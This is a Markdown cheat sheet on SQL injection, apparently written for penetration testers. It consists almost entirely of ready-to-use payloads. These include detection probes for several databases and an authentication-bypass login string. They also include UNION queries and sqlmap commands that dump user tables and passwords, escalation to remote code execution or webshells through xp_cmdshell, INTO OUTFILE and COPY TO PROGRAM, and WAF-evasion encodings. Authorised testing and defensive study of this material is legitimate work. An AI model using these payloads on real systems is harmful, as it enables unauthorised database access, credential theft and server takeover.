# SQL Injection — detect, exploit, verify

## Detect
- Append `'` and `"` to each parameter; a 500 / DB error string (`SQL syntax`, `Unclosed quotation`, `ORA-`, `PG::`, `SQLSTATE`) = classic error-based.
- Quote-differential (no error needed): `id=2'` breaks the query (page changes a lot), `id=2''` restores it — reliable on blind targets.
- Boolean-based: `id=2 AND 1=1` == baseline, `id=2 AND 1=2` differs -> injectable. Strip volatile tokens (CSRF, timestamps) before comparing.
- Time-based (fully blind): `1 AND SLEEP(5)` (MySQL), `1; WAITFOR DELAY '0:0:5'` (MSSQL), `1 AND pg_sleep(5)` (Postgres), `1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)` (Oracle). Confirm the delay reproduces and control (`SLEEP(0)`) is fast.
- Login forms: `' OR '1'='1'-- -` in the username often bypasses auth (auth-bypass SQLi) — response differs from a bad login (redirect, new session cookie).

## Exploit
- Find columns: `ORDER BY n` until error, or `UNION SELECT NULL,NULL,...` until the column count matches; put a marker in each to find reflected columns.
- Fingerprint DBMS: `@@version` (MySQL/MSSQL), `version()` (Postgres), `banner FROM v$version` (Oracle).
- Dump schema: MySQL `information_schema.tables/columns`; MSSQL `sysobjects`/`syscolumns`; Postgres `information_schema`; Oracle `all_tables`.
- Extract creds: `UNION SELECT username,password FROM users`. For blind, use substring + binary search on time/boolean oracle, or automate with sqlmap `--dump -T users`.
- Escalate: MSSQL `xp_cmdshell` (RCE), MySQL `INTO OUTFILE` (webshell if FILE priv + writable webroot), Postgres `COPY ... TO PROGRAM` (RCE), `LOAD_FILE()` to read files.

## Verify / prove impact
- UNION reflect a known string, or extract `current_user`/DB version, or (best) dump one row of a real table. sqlmap: `sqlmap -u URL -p id --batch --dump -T users`.

## Filter / WAF bypass
- Comments `/**/`, `/*!50000SELECT*/`; case swap; `UNION` -> `UNI/**/ON`; encode (URL, double-URL, hex `0x...`, char()/chr()); `OR` -> `||`; whitespace -> `%0a`,`%09`,`/**/`,`+`. NoSQL: `[$ne]=`, `[$gt]=`, `'||'1'=='1`.
